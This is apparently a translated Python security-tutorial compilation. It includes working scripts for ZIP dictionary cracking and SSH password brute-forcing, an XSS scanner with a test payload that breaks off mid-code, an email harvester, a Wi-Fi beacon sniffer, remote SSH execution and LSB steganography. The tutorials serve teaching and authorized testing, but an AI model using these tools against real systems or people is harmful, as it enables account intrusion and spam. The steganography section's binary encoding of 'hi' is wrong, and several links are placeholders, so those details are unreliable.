## 项目 13：在 Python 中暴力破解 ZIP 文件密码

学习如何使用 Python 内置的 zipfile 模块，通过字典攻击破解 zip 文件密码。

假设你被指派调查一台嫌疑人的计算机，并发现一个似乎非常有用但受密码保护的 zip 文件。在本教程中，你将编写一个简单的 Python 脚本，尝试使用[字典攻击](https://en.wikipedia.org/wiki/Dictionary_attack)破解 zip 文件的密码。

请注意，有更方便的工具可以在 [Linux 中破解 zip 文件](https://www.hackingarticles.in/5-ways-to-crack-zip-file-password/)，例如 John the Ripper 或 fcrackzip（[本教程](https://www.hackingarticles.in/5-ways-to-crack-zip-file-password/)向你展示如何使用它们），本教程的目标是使用 Python 编程语言完成同样的事情。

我们将使用 Python 内置的 zipfile 模块，以及第三方 [tqdm](https://github.com/tqdm/tqdm) 库来快速打印进度条：

```
pip3 install tqdm
```

如前所述，我们将使用字典攻击，这意味着我们需要一个字典文件来暴力破解这个受密码保护的 zip 文件。在本教程中，我们将使用大型 rockyou 字典文件（大小约为 133MB），如果你使用的是 Kali Linux，可以在 /usr/share/wordlists/rockyou.txt.gz 路径下找到它。否则，你可以从[这里](https://www.kaggle.com/datasets/wjburns/large-password-list)下载。

你也可以[使用 crunch 工具生成自定义字典文件](https://www.hackingarticles.in/generate-wordlist-crunch-tool/)，完全按照你的要求指定。

打开一个新的 Python 文件并跟随操作：

```
import zipfile
from tqdm import tqdm
```

让我们指定目标 zip 文件和字典文件路径：

```
# 你想使用的字典文件路径，必须在当前目录中可用
wordlist = "rockyou.txt"
# 你想破解密码的 zip 文件
zip_file = "secret.zip"
```

要在 Python 中读取 zip 文件，我们使用 zipfile.ZipFile 类，它提供了打开、读取、写入、关闭、列出和提取 zip 文件的方法（我们这里只使用 extractall() 方法）：

```
# 初始化 Zip File 对象
zip_file = zipfile.ZipFile(zip_file)
# 计算字典文件中的单词数量
n_words = len(list(open(wordlist, "rb")))
# 打印密码总数
print("Total passwords to test:", n_words)
```

注意我们读取了整个字典文件，然后只获取了要测试的密码数量，这对 tqdm 很有用，这样我们就可以跟踪暴力破解的进度，以下是代码的其余部分：

```
with open(wordlist, "rb") as wordlist:
    for word in tqdm(wordlist, total=n_words, unit="word"):
        try:
            zip_file.extractall(pwd=word.strip())
        except:
            continue
        else:
            print("[+] Password found:", word.decode().strip())
            exit(0)
print("[!] Password not found, try other wordlist.")
```

由于 wordlist 现在是一个 Python 生成器，使用 tqdm 不会提供太多进度信息，这就是我引入 total 参数的原因，以便让 tqdm 了解文件中有多少个单词。

我们打开字典文件并逐个单词读取，尝试将其作为密码来提取 zip 文件，读取整行会包含换行符，因此我们使用 strip() 方法去除空白字符。

extractall() 方法在密码不正确时会引发异常，因此在这种情况下我们可以跳过并尝试下一个密码，否则，我们打印出正确的密码并退出程序。

我对代码进行了一些修改，以便从命令行参数接受 zip 和字典文件，可以在这里查看。

查看我的结果：

```
root@rockikz:~# gunzip /usr/share/wordlists/rockyou.txt.gz
root@rockikz:~# python3 zip_cracker.py secret.zip
/usr/share/wordlists/rockyou.txt
Total passwords to test: 14344395
3%| | 435977/14344395 [01:15<40:55, 5665.23word/s]
[+] Password found: abcdef12345
```

如你所见，我在大约 43.5 万次尝试后找到了密码，耗时在我的机器上大约需要一分钟。请注意，rockyou 字典包含超过 1400 万个单词，这些是按使用频率排序的最常用密码。

好了，我们已经成功构建了一个简单但实用的脚本来破解 zip 文件密码，如果使用这个列表未能破解，请尝试使用更大的字典。

## 结论

最后，我强烈建议你[使用多线程](use multiple threads)来更快地破解密码，如果你成功做到了，请在下方评论区与我们分享你的结果！

> **免责声明**：*请仅将此脚本用于你有权访问的文件。否则，我们不对任何滥用行为负责。*

## 项目 14：使用 Scapy 在 Python 中构建 WiFi 扫描器

使用 Scapy 在 Python 中构建一个 Wi-Fi 扫描器，用于发现并显示附近可用的无线网络及其 MAC 地址、dBm 信号强度、信道和加密类型。

你是否曾想构建一个工具来显示附近的无线网络及其 MAC 地址和其他一些有用信息？那么，在本教程中，我们将使用 Python 中的 Scapy 库构建一个 Wi-Fi 扫描器。

如果你在这个领域已经有一段时间了，你可能见过 [airodump-ng](airodump-ng) 工具，它可以嗅探、捕获和解码 [802.11 帧](https://en.wikipedia.org/wiki/802.11_frame)，以漂亮的格式显示附近的无线网络。在本教程中，我们将做一个类似的工具。

## 开始

首先，你需要[安装 Scapy](https://scapy.readthedocs.io/en/latest/installation.html)，我已经克隆了开发版本，你也可以使用 pip 安装：

```
pip3 install scapy
```

或者你可以从 Github 克隆当前的开发版本：

```
git clone https://github.com/secdev/scapy.git
cd scapy
sudo python setup.py install
```

> **注意：** 本教程假设你使用任何基于 Unix 的环境，也建议你使用 [Kali Linux](https://www.kali.org/)。

之后，我们将使用 [pandas](https://pandas.pydata.org/) 仅用于以漂亮的格式打印（你显然可以更改）：

```
pip3 install pandas
```

现在，如果你没有在网络接口上启用监控模式，本教程的代码将无法工作，请安装 [aircrack-ng](https://www.aircrack-ng.org/)（Kali 预装）并运行以下命令：

![](img/ce56e3401d1cf59e9d69052094d3d98b_96_0.png)

现在你可以使用 iwconfig 检查你的接口名称：

![](img/ce56e3401d1cf59e9d69052094d3d98b_96_1.png)

如你所见，我们的接口现在处于监控模式，名称为 "wlan0mon"。

你也可以使用 iwconfig 本身将你的网卡更改为监控模式：

```
sudo ifconfig wlan0 down
sudo iwconfig wlan0 mode monitor
```

## 编写代码

让我们开始吧，打开一个新的 Python 文件并导入必要的模块：

```
from scapy.all import *
from threading import Thread
import pandas
import time
import os
```

接下来，我们需要初始化一个空的数据框来存储我们的网络：

```
# 初始化将包含所有附近接入点的网络数据框
networks = pandas.DataFrame(columns=["BSSID", "SSID", "dBm_Signal",
"Channel", "Crypto"])
# 设置索引 BSSID（接入点的 MAC 地址）
networks.set_index("BSSID", inplace=True)
```

所以我将 BSSID（接入点的 MAC 地址）设置为每行的索引，因为它对每个设备都是唯一的。

如果你熟悉 Scapy，那么你肯定知道我们将使用 sniff() 函数，该函数接受一个回调函数，每当嗅探到一个数据包时就会执行该函数，让我们实现这个函数：

```
def callback(packet):
    if packet.haslayer(Dot11Beacon):
        # 提取网络的 MAC 地址
        bssid = packet[Dot11].addr2
        # 获取其名称
        ssid = packet[Dot11Elt].info.decode()
        try:
            dbm_signal = packet.dBm_AntSignal
        except:
            dbm_signal = "N/A"
        # 提取网络统计信息
        stats = packet[Dot11Beacon].network_stats()
        # 获取接入点的信道
        channel = stats.get("channel")
        # 获取加密类型
        crypto = stats.get("crypto")
        networks.loc[bssid] = (ssid, dbm_signal, channel, crypto)
```

这个回调函数确保嗅探到的数据包具有信标层，如果是这种情况，它将提取 BSSID、SSID（接入点名称）、信号和一些统计信息。Scapy 的 Dot11Beacon 类有一个很棒的 network_stats() 函数，可以从网络中提取一些有用的信息，例如信道、速率和加密类型。最后，我们将这些信息添加到以 BSSID 为索引的数据框中。

你会遇到一些没有 SSID（ssid 等于 ""）的网络，这是一个隐藏网络的标志。在隐藏网络中，接入点将信息字段留空以隐藏网络名称的发现，你仍然可以使用本教程的脚本找到它们，但没有网络名称。

现在我们需要一种方法来可视化这个数据框。由于我们将使用 sniff() 函数（它会阻塞并在主线程中开始嗅探），我们需要[使用一个单独的线程](https://www.google.com/search?q=use+a+separate+thread)来打印 `networks` 数据框的内容，以下代码实现了这一点：

```
def print_all():
    while True:
        os.system("clear")
        print(networks)
        time.sleep(0.5)
```

现在是主代码：

```
if __name__ == "__main__":
    # 接口名称，使用 iwconfig 检查
    interface = "wlan0mon"
    # 启动打印所有网络的线程
    printer = Thread(target=print_all)
    printer.daemon = True
    printer.start()
    # 开始嗅探
    sniff(prn=callback, iface=interface)
```

**另请学习：** [如何在 Python 中进行 SYN 洪泛攻击](https://www.thepythoncode.com/article/syn-flooding-python)。

## 更改信道

现在如果你执行这个，你会注意到并非所有附近的网络都可用，这是因为我们只监听一个 [WLAN 信道](https://en.wikipedia.org/wiki/List_of_WLAN_channels)。我们可以使用 iwconfig 命令来更改信道，以下是它的 Python 函数：

```
def change_channel():
    ch = 1
    while True:
        os.system(f"iwconfig {interface} channel {ch}")
        # 每 0.5 秒从 1 到 14 切换信道
        ch = ch % 14 + 1
        time.sleep(0.5)
```

例如，如果你想更改为信道 2，命令将是：

```
iwconfig wlan0mon channel 2
```

很好，这将每 0.5 秒从 1 到 14 递增地更改信道，生成运行此函数的[守护线程](https://example.com)：

```
# 启动信道更改器
channel_changer = Thread(target=change_channel)
channel_changer.daemon = True
channel_changer.start()
```

> **注意：** 信道 12 和 13 在低功率模式下允许，而信道 14 被禁止，仅在日本允许。

请注意，我们将线程的 `daemon` 属性设置为 `True`，因此该线程将在程序退出时结束，查看[本教程](https://example.com)了解更多关于守护线程的信息。

查看完整代码[此处](https://example.com)。

以下是我的执行截图：

![](img/ce56e3401d1cf59e9d69052094d3d98b_101_0.png)

## 结论

好了，在本教程中，我们使用 Scapy 库编写了一个简单的 Wi-Fi 扫描器，它可以嗅探和解码接入点每次传输的[信标帧](https://example.com)，它们用于宣布无线网络的存在。

## 如何在 Python 中制作电子邮件提取器

构建一个 Python 工具，使用 requests-html 库和 Python 中的正则表达式自动从任何网页中提取电子邮件地址。

电子邮件提取器或收集器是一种软件，用于从在线和离线来源提取电子邮件地址，生成大量地址列表。尽管这些提取器可以用于多种合法目的，例如营销活动，但不幸的是，它们主要用于发送垃圾邮件和网络钓鱼邮件。

由于如今网络是互联网上的主要信息来源，本教程中，你将学习如何使用 [requests-html](https://docs.python-requests.org/) 库在 Python 中构建这样一个工具，从网页中提取电子邮件地址。

由于许多网站使用 [JavaScript](https://www.javascript.com/) 加载数据，而不是直接渲染 HTML 代码，我选择了 requests-html 库，因为它支持 JavaScript 驱动的网站。

**相关文章：** [如何在 Python 中使用 smtplib 模块发送电子邮件](https://www.python.org/)。

好了，让我们开始吧，首先需要安装 requests-html：

```
pip3 install requests-html
```

开始编写代码：

```
import re
from requests_html import HTMLSession
```

这里我们需要 [re](https://docs.python.org/3/library/re.html) 模块，因为我们将使用[正则表达式](https://www.regular-expressions.info/)从 HTML 内容中提取电子邮件。如果你不确定什么是正则表达式，它基本上是定义搜索模式的字符序列（详情请查看[本教程](https://www.regular-expressions.info/)）。

我从 [这个 stackoverflow 回答](https://stackoverflow.com/questions/201323/how-to-validate-an-email-address-using-a-regular-expression)中获取了最常用且准确的电子邮件地址正则表达式：

```
url = "https://www.randomlists.com/email-addresses"
EMAIL_REGEX = r"""(?:[a-z0-9!#$%&'*+/=?^_`{|}~-]+(?:\.[a-z0-9!#$%&'*+/=?^_`{|}~-]+)*|"(?:[\x01-\x08\x0b\x0c\x0e-\x1f\x21\x23-\x5b\x5d-\x7f]|\[\x01-\x09\x0b\x0c\x0e-\x7f])*")@(?:(?:[a-z0-9](?:[a-z0-9-]*[a-z0-9])?\.)+[a-z0-9](?:[a-z0-9-]*[a-z0-9])?|\[(?:(?:(2(5[0-5]|[0-4][0-9])|1[0-9][0-9]|[1-9]?[0-9]))\.){3}(?:(2(5[0-5]|[0-4][0-9])|1[0-9][0-9]|[1-9]?[0-9]))|[a-z0-9-]*[a-z0-9]:(?:[\x01-\x08\x0b\x0c\x0e-\x1f\x21-\x5a\x53-\x7f]|\[\x01-\x09\x0b\x0c\x0e-\x7f])+)\])"""
```

我知道，它很长，但这是目前定义电子邮件地址通用表达方式的最佳正则表达式。

url 字符串是我们要从中抓取电子邮件地址的 URL，我使用了一个生成随机电子邮件地址的网站（它使用 Javascript 加载数据）。

让我们初始化 HTML 会话，这是一个用于 cookie 持久化和连接池的可消耗会话：

```
# 初始化一个 HTTP 会话
session = HTMLSession()
```

现在向该 URL 发送 GET 请求：

```
# 获取 HTTP 响应
r = session.get(url)
```

如果你确定要抓取电子邮件地址的网站使用 JavaScript 加载大部分数据，那么你需要执行以下代码行：

```
# 用于 JavaScript 驱动的网站
r.html.render()
```

这将在 [Chromium](https://www.chromium.org/) 中重新加载网站，并用执行了 Javascript 的更新版本替换 HTML 内容。当然，这需要一些时间，这就是为什么你只在网站使用 JavaScript 加载数据时才需要执行此操作。

**注意：** *首次执行 render() 方法会自动为你下载 Chromium，因此这需要一些时间。*

现在我们有了 HTML 内容和电子邮件地址正则表达式，开始提取：

```
for re_match in re.finditer(EMAIL_REGEX, r.html.raw_html.decode()):
    print(re_match.group())
```

re.finditer() 方法返回一个迭代器，遍历字符串中所有不重叠的匹配项。对于每个匹配项，迭代器返回一个匹配对象，这就是为什么我们使用 group() 方法访问匹配的字符串（电子邮件地址）。

以下是我的执行结果：

- msherr@comcast.net
- miyop@yahoo.ca
- ardagna@yahoo.ca
- tokuhirom@att.net
- atmarks@comcast.net
- isotopian@live.com
- hoyer@msn.com
- ozawa@yahoo.com
- mchugh@outlook.com
- sriha@outlook.com
- monopole@sbcglobal.net
- monopole@sbcglobal.net

太棒了，只需几行代码，我们就能从任何想要的网页中抓取电子邮件地址！

你可以扩展此代码来构建一个爬虫，[提取所有网站 URL](https://example.com)，并在你找到的每个页面上运行此代码，然后将它们保存到文件中。然而，有些网站会发现你是一个机器人而不是人类在浏览网站，因此会阻止你的 IP 地址，这种情况下你需要[使用代理服务器](https://example.com)。请在下面的评论中告诉我们你用这个做了什么！

## 项目 15：在 Python 中构建一个 XSS 漏洞扫描器

构建一个 Python 脚本，使用 requests 和 BeautifulSoup 检测网页中的 XSS 漏洞。

**跨站脚本攻击**（也称为 **XSS**）是一种 Web 安全漏洞，允许攻击者破坏用户与易受攻击的 Web 应用程序的交互。攻击者旨在通过在正常网页中包含恶意代码，在受害者的 Web 浏览器中执行脚本。允许此类攻击的缺陷在具有用户输入的 Web 应用程序中相当普遍。

在本教程中，你将学习如何从头开始编写一个 Python 脚本来检测此漏洞。

我们需要安装这些库：

```
pip3 install requests bs4
```

好了，开始：

```
import requests
from pprint import pprint
from bs4 import BeautifulSoup as bs
from urllib.parse import urljoin
```

由于这类 Web 漏洞是在用户输入和表单中被利用的，因此我们需要用一些 javascript 代码填写我们看到的任何表单。所以，让我们首先创建一个函数，从任何网页的 HTML 内容中获取所有表单（摘自[本教程](https://realpython.com/beautiful-soup-web-scraping-python/)）：

```
def get_all_forms(url):
    """给定一个 `url`，返回 HTML 内容中的所有表单"""
    soup = bs(requests.get(url).content, "html.parser")
    return soup.find_all("form")
```

现在这个函数返回一个包含 soup 对象的表单列表，我们需要一种方法来提取每个表单的详细信息和属性（例如 action、method 和各种 input 属性），下面的函数正是做这个的：

```
def get_form_details(form):
    """
    此函数提取关于 HTML `form` 的所有可能有用的信息
    """
    details = {}
    # 获取表单 action（目标 url）
    action = form.attrs.get("action").lower()
    # 获取表单 method（POST、GET 等）
    method = form.attrs.get("method", "get").lower()
    # 获取所有 input 详细信息，如 type 和 name
    inputs = []
    for input_tag in form.find_all("input"):
        input_type = input_tag.attrs.get("type", "text")
        input_name = input_tag.attrs.get("name")
        inputs.append({"type": input_type, "name": input_name})
    # 将所有内容放入结果字典
    details["action"] = action
    details["method"] = method
    details["inputs"] = inputs
    return details
```

获取表单详细信息后，我们需要另一个函数来提交任何给定的表单：

```
def submit_form(form_details, url, value):
    """
    提交 `form_details` 中给出的表单
    参数：
        form_details (list)：包含表单信息的字典
        url (str)：包含该表单的原始 URL
        value (str)：这将被替换到所有文本和搜索输入中
    返回表单提交后的 HTTP 响应
    """
    # 构造完整 URL（如果 action 中提供的 url 是相对路径）
    target_url = urljoin(url, form_details["action"])
    # 获取输入
    inputs = form_details["inputs"]
    data = {}
    for input in inputs:
        # 将所有文本和搜索值替换为 `value`
        if input["type"] == "text" or input["type"] == "search":
            input["value"] = value
        input_name = input.get("name")
        input_value = input.get("value")
        if input_name and input_value:
            # 如果 input name 和 value 不为 None，
            # 则将它们添加到表单提交的数据中
            data[input_name] = input_value
    if form_details["method"] == "post":
        return requests.post(target_url, data=data)
    else:
        # GET 请求
        return requests.get(target_url, params=data)
```

上面的函数接受 form_details 作为参数，这是我们刚刚编写的 get_form_details() 函数的输出，包含所有表单详细信息，它还接受原始 HTML 表单所在的 url，以及设置到每个文本或搜索输入字段的值。

提取表单信息后，我们只需使用 requests.get() 或 requests.post() 方法（取决于表单方法）提交表单。

现在我们有了从网页中提取所有表单详细信息并提交它们的现成函数，现在扫描 XSS 漏洞就很容易了：

```
def scan_xss(url):
    """
    给定一个 `url`，打印所有存在 XSS 漏洞的表单，
    如果存在漏洞则返回 True，否则返回 False
    """
    # 从 URL 获取所有表单
    forms = get_all_forms(url)
    print(f"[+] 在 {url} 上检测到 {len(forms)} 个表单。")
    js_script = "<Script>alert('hi')</scripT>"
    # 返回值
    is_vulnerable = False
    # 遍历所有表单
    for form in forms:
```

## 如何在Python中远程执行Shell命令

学习如何使用paramiko库在Python中远程执行shell命令和脚本。

你是否曾想以远程方式快速在你的Linux机器上执行某些命令？或者你想定期在服务器上执行一些代码行以实现自动化？在本教程中，你将学习如何编写一个简单的Python脚本，以远程方式在你的Linux机器上执行shell命令。

**相关文章：** [如何在Python中暴力破解SSH服务器](https://www.google.com)。

我们将使用paramiko库，先安装它：

```
pip3 install paramiko
```

定义一些连接凭证：

```
import paramiko

hostname = "192.168.1.101"
username = "test"
password = "abc123"
```

在上面的代码中，我定义了主机名、用户名和密码，这是我的本地Linux机器，你需要根据你的情况编辑这些变量，或者你可能想使用argparse模块进行命令行参数解析，就像我们通常在此类任务中做的那样。

请注意，使用这样的凭证连接SSH并不安全，你可以配置你的SSH监听守护进程仅接受公钥认证，而不是使用密码。然而，为了演示目的，我们将使用密码。

## 执行Shell命令

现在，让我们创建一个你希望在该远程机器上执行的命令列表：

```
commands = [
    "pwd",
    "id",
    "uname -a",
    "df -h"
]
```

在这个例子中，只是一些输出操作系统相关信息的简单命令。

以下代码负责初始化SSH客户端并连接到服务器：

```
# initialize the SSH client
client = paramiko.SSHClient()
# add to known hosts
client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
try:
    client.connect(hostname=hostname, username=username, password=password)
except:
    print("[!] Cannot connect to the SSH Server")
    exit()
```

现在，让我们遍历刚刚定义的命令并逐一执行它们：

```
# execute the commands
for command in commands:
    print("="*50, command, "="*50)
    stdin, stdout, stderr = client.exec_command(command)
    print(stdout.read().decode())
    err = stderr.read().decode()
    if err:
        print(err)
```

以下是我的结果：

```
================================================== pwd
==================================================
/home/test
```

```
================================================================ id
================================================================
uid=1000(test) gid=0(root) groups=0(root),27(sudo)
```

```
================================================================ uname -a ================================================================
Linux rockikz 4.17.0-kali1-amd64 #1 SMP Debian 4.17.8-1kali1 (2018-07-24) x86_64 GNU/Linux
```

```
================================================================ df -h ================================================================
Filesystem      Size  Used Avail Use% Mounted on
udev            1.9G     0  1.9G   0% /dev
tmpfs           392M  6.2M  386M   2% /run
/dev/sda1       452G  410G   19G  96% /
tmpfs           2.0G     0  2.0G   0% /dev/shm
tmpfs           5.0M     0  5.0M   0% /run/lock
tmpfs           2.0G     0  2.0G   0% /sys/fs/cgroup
tmpfs           392M   12K  392M   1% /run/user/131
tmpfs           392M     0  392M   0% /run/user/1000
```

太棒了，这些命令成功在我的Linux机器上执行了！

## 执行脚本

既然你知道了如何逐一执行命令，让我们再深入一点，执行整个shell（.sh）脚本。

考虑这个脚本（命名为"script.sh"）：

```
cd Desktop
mkdir test_folder
cd test_folder
echo "$PATH" > path.txt
```

在SSH连接之后，我们不再遍历命令，而是读取这个脚本的内容并执行它：

```
# read the BASH script content from the file
bash_script = open("script.sh").read()
# execute the BASH script
stdin, stdout, stderr = client.exec_command(bash_script)
# read the standard output and print it
print(stdout.read().decode())
# print errors if there are any
err = stderr.read().decode()
if err:
    print(err)
# close the connection
client.close()
```

exec_command()方法使用默认shell（BASH、SH或其他）执行脚本，并分别返回标准输入、标准输出和标准错误，我们将从stdout和stderr读取（如果有的话），然后关闭SSH连接。

执行上述代码后，在桌面上创建了一个新的test_folder文件夹，里面有一个包含全局$PATH变量的文本文件：

```
fullclip@rockikz:~/Desktop$ ls
HELLO  test_folder
fullclip@rockikz:~/Desktop$ cd test_folder/
fullclip@rockikz:~/Desktop/test_folder$ ls
path.txt
fullclip@rockikz:~/Desktop/test_folder$ cat path.txt
/usr/local/bin:/usr/bin:/bin:/usr/games
fullclip@rockikz:~/Desktop/test_folder$
```

## 结论

如你所见，这在许多场景下都很有用，例如，你可能想仅通过远程执行Python脚本来管理你的服务器，你可以做任何你想做的事情！

顺便说一句，如果你想在远程服务器上运行更复杂的任务，你可能需要考虑使用[Ansible](https://www.ansible.com/)。

你也可以使用[Fabric](http://www.fabfile.org/)库，因为它是一个高级Python库，专门设计用于通过SSH远程执行shell命令，它建立在[Invoke](http://www.pyinvoke.org/)和[Paramiko](https://www.paramiko.org/)之上。

请随意编辑代码，例如，你可能想用argparse解析命令行参数。

## 项目16：暴力破解SSH

## Python 中的服务器

编写一个 Python 脚本，使用 Python 的 paramiko 库对 SSH 服务器进行 SSH 凭据的暴力破解。

暴力破解攻击是一种通过反复尝试大量密码组合来突破需要身份验证的系统的活动。有许多开源工具可用于[在 Linux 中暴力破解 SSH](https://example.com)，例如 Hydra、Nmap 和 Metasploit。然而，在本教程中，你将学习如何使用 Python 编程语言制作一个 SSH 暴力破解脚本。

我们将使用 [paramiko](https://example.com) 库，它为我们提供了一个简单的 SSH 客户端接口，让我们安装它：

```
pip3 install paramiko colorama
```

我们使用 colorama 只是为了[彩色打印](https://example.com)，没有其他用途。

打开一个新的 Python 文件并导入所需的模块：

```
import paramiko
import socket
import time
from colorama import init, Fore
```

定义一些我们将要使用的颜色：

```
# initialize colorama
init()

GREEN = Fore.GREEN
RED   = Fore.RED
RESET = Fore.RESET
BLUE  = Fore.BLUE
```

现在让我们构建一个函数，给定主机名、用户名和密码，它会告诉我们该组合是否正确：

```
def is_ssh_open(hostname, username, password):
    # initialize SSH client
    client = paramiko.SSHClient()
    # add to know hosts
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        client.connect(hostname=hostname, username=username,
                       password=password, timeout=3)
    except socket.timeout:
        # this is when host is unreachable
        print(f"{RED}[!] Host: {hostname} is unreachable, timed out. {RESET}")
        return False
    except paramiko.AuthenticationException:
        print(f"[!] Invalid credentials for {username}:{password}")
        return False
    except paramiko.SSHException:
        print(f"{BLUE}[*] Quota exceeded, retrying with delay...{RESET}")
        # sleep for a minute
        time.sleep(60)
        return is_ssh_open(hostname, username, password)
    else:
        # connection was established successfully
        print(f"{GREEN}[+] Found combo:\n\tHOSTNAME: {hostname}\n\tUSERNAME: {username}\n\tPASSWORD: {password}{RESET}")
        return True
```

这里有很多内容需要讲解。首先，我们使用 paramiko.SSHClient() 类初始化我们的 SSH 客户端，该类是与 SSH 服务器会话的高级表示。

其次，我们设置连接到没有已知主机密钥的服务器时使用的策略，我们使用了 paramiko.AutoAddPolicy()，这是一个自动将主机名和新的主机密钥添加到本地主机密钥并保存的策略。

最后，我们尝试连接到 SSH 服务器并使用 client.connect() 方法进行身份验证，超时时间为 3 秒，该方法会引发：

- **socket.timeout**：当主机在 3 秒内不可达时。
- **paramiko.AuthenticationException**：当用户名和密码组合不正确时。
- **paramiko.SSHException**：当在短时间内进行了大量登录尝试时，换句话说，服务器检测到这是某种暴力破解，我们会知道这一点并休眠一分钟，然后递归地使用相同的参数再次调用该函数。

如果上述异常都没有引发，则连接成功建立且凭据正确，在这种情况下我们返回 True。

由于这是一个命令行脚本，我们将解析在命令行中传递的参数：

```
if __name__ == "__main__":
    import argparse
    parser = argparse.ArgumentParser(description="SSH Bruteforce Python script.")
    parser.add_argument("host", help="Hostname or IP Address of SSH Server to bruteforce.")
    parser.add_argument("-P", "--passlist", help="File that contain password list in each line.")
    parser.add_argument("-u", "--user", help="Host username.")

    # parse passed arguments
    args = parser.parse_args()
    host = args.host
    passlist = args.passlist
    user = args.user
    # read the file
    passlist = open(passlist).read().splitlines()
    # brute-force
    for password in passlist:
        if is_ssh_open(host, user, password):
            # if combo is valid, save it to a file
            open("credentials.txt", "w").write(f"{user}@{host}:{password}")
            break
```

我们基本上解析了参数以检索主机名、用户名和密码列表文件，然后遍历字典中的所有密码，我在本地 SSH 服务器上运行了这个，这是截图：

```
C:\Users\STRIX\Desktop\vscodes\ssh-client>python bruteforce_ssh.py 192.168.1.101 -u test -P wordlist.txt
[!] Invalid credentials for test:123456
[!] Invalid credentials for test:12345
[!] Invalid credentials for test:123456789
[!] Invalid credentials for test:password
[!] Invalid credentials for test:iloveyou
[!] Invalid credentials for test:princess
[!] Invalid credentials for test:12345678
[!] Invalid credentials for test:1234567
[+] Found combo:
    HOSTNAME: 192.168.1.101
    USERNAME: test
    PASSWORD: abc123
```

wordlist.txt 是一个 Nmap 密码列表文件，包含超过 5000 个密码，我基本上是从 Kali Linux 操作系统中路径 "/usr/share/wordlists/nmap.lst" 下获取的。但是，如果你想生成自己的自定义字典，我鼓励你[使用 Crunch 工具](https://github.com/your-repo)。

## 免责声明

> 请在你有权测试的服务器或机器上进行测试，否则我们不承担责任。

好了，我们基本上完成了本教程，看看你如何扩展这个脚本以[使用多线程](https://github.com/your-repo)进行快速暴力破解。

## 项目 17：使用 Python 在图像中隐藏数据

学习如何使用 OpenCV 和 Numpy 在 Python 中使用隐写术最低有效位技术在图像中隐藏秘密数据。

在本教程中，你将学习如何使用 OpenCV 和 NumPy 库在 Python 中将数据隐藏到图像中。这被称为隐写术。

目录：

- [什么是隐写术？](What is Steganography?)
- [什么是最低有效位？](What is the Least Significant Bit?)
- [入门](Getting Started)
    - [将数据转换为二进制的便捷函数](Handy Function to Convert Data into Binary)
    - [在图像中隐藏文本](Hiding Text Inside the Image)
    - [从图像中提取文本](Extracting Text from the Image)
- [在图像中隐藏文件](Hiding Files Inside Images)
- [运行代码](Running the Code)
- [结论](Conclusion)

## 什么是隐写术？

**隐写术**是将文件、消息、图像或视频隐藏在另一个文件、消息、图像或视频中的实践。隐写术一词源自希腊语 "***steganos***"（意为隐藏或覆盖）和 "***graphe***"（意为书写）。

黑客经常使用它在图像、视频或音频文件等媒体文件中隐藏秘密消息或数据。尽管隐写术有许多合法用途，例如数字水印，但恶意软件程序员也被发现使用它来混淆恶意代码的传输。

在本教程中，我们将编写 Python 代码，使用[最低有效位](Least Significant Bit)来隐藏文本消息。

## 什么是最低有效位？

**最低有效位** (LSB) 是一种修改每个像素的最后一位并用数据位替换的技术。这种方法仅适用于[无损压缩](Lossless-compression)图像，这意味着文件以压缩格式存储。然而，这种压缩不会导致数据丢失或修改。PNG、TIFF 和 BMP 是无损压缩图像文件格式的示例。

正如你可能已经知道的，图像由多个像素组成，每个像素包含三个值（红色、绿色和蓝色）；这些值的范围是 0 到 255。换句话说，它们是 8 位值。例如，值 225 的二进制是 11100001，依此类推。

为了简化过程，让我们举一个例子来说明这种技术是如何工作的；假设我想在一个 4x3 的图像中隐藏消息 "hi"。以下是示例图像像素值：

```
[[(225, 12, 99), (155, 2, 50), (99, 51, 15), (15, 55, 22)],
[(155, 61, 87), (63, 30, 17), (1, 55, 19), (99, 81, 66)],
[(219, 77, 91), (69, 39, 50), (18, 200, 33), (25, 54, 190)]]
```

通过查看 ASCII 表，我们可以将 "hi" 消息转换为十进制值，然后转换为二进制：

```
0110100 0110101
```

现在，我们逐个遍历像素值；将它们转换为二进制后，我们按顺序将每个最低有效位替换为该消息位。225 是 1110000**1**，我们替换最后一位（高亮显示），右边的位 (1)，用第一个数据位 (0) 替换，结果是 11100000，意味着现在是 224。

之后，我们转到下一个值，即 0000110**0**，并将最后一位替换为下一个数据位 (1)，依此类推，直到数据完全编码。

这只会将像素值修改 +1 或 -1，这在视觉上是不明显的。你也可以使用 2-最低有效位，这将使像素值在 -3 到 +3 的范围内变化。

以下是结果像素值（你可以自己检查）：

```
[[(224, 13, 99), (154, 3, 50), (98, 50, 15), (15, 54, 23)],
```

当你要隐藏的数据稍大，仅使用最低有效位无法完全嵌入图像时，你也可以使用三到四个最低有效位。在接下来的章节中，我们将添加一个选项，允许你使用任意数量的位。

## 入门指南

既然我们已经理解了将要使用的技术，现在让我们深入探讨 Python 实现；我们将使用 OpenCV 来操作图像，你也可以使用任何其他你喜欢的图像处理库（例如 PIL）：

```
pip3 install opencv-python numpy
```

打开一个新的 Python 文件，跟随我们一起操作：

```
import cv2
import numpy as np
```

## 将数据转换为二进制的便捷函数

让我们首先实现一个函数，将任何类型的数据转换为二进制格式，我们将在编码和解码阶段使用它来将秘密数据和像素值转换为二进制：

```
def to_bin(data):
    """Convert `data` to binary format as string"""
    if isinstance(data, str):
        return ''.join([ format(ord(i), "08b") for i in data ])
    elif isinstance(data, bytes):
        return "".join([ format(i, "08b") for i in data ])
    elif isinstance(data, np.ndarray):
        return [ format(i, "08b") for i in data ]
    elif isinstance(data, int) or isinstance(data, np.uint8):
        return format(data, "08b")
    else:
        raise TypeError("Type not supported.")
```

## 在图像中隐藏文本

下面的函数将负责将文本数据隐藏在图像中：

```
def encode(image_name, secret_data):
    # read the image
    image = cv2.imread(image_name)
    # maximum bytes to encode
    n_bytes = image.shape[0] * image.shape[1] * 3 // 8
    print("[*] Maximum bytes to encode:", n_bytes)
    if len(secret_data) > n_bytes:
        raise ValueError("[!] Insufficient bytes, need bigger image or less data.")
    print("[*] Encoding data...")
    # add stopping criteria
    secret_data += "====="
    data_index = 0
    # convert data to binary
    binary_secret_data = to_bin(secret_data)
    # size of data to hide
    data_len = len(binary_secret_data)
    for row in image:
        for pixel in row:
            # convert RGB values to binary format
            r, g, b = to_bin(pixel)
            # modify the least significant bit only if there is still data to store
            if data_index < data_len:
                # least significant red pixel bit
                pixel[0] = int(r[:-1] + binary_secret_data[data_index], 2)
                data_index += 1
            if data_index < data_len:
                # least significant green pixel bit
                pixel[1] = int(g[:-1] + binary_secret_data[data_index], 2)
                data_index += 1
            if data_index < data_len:
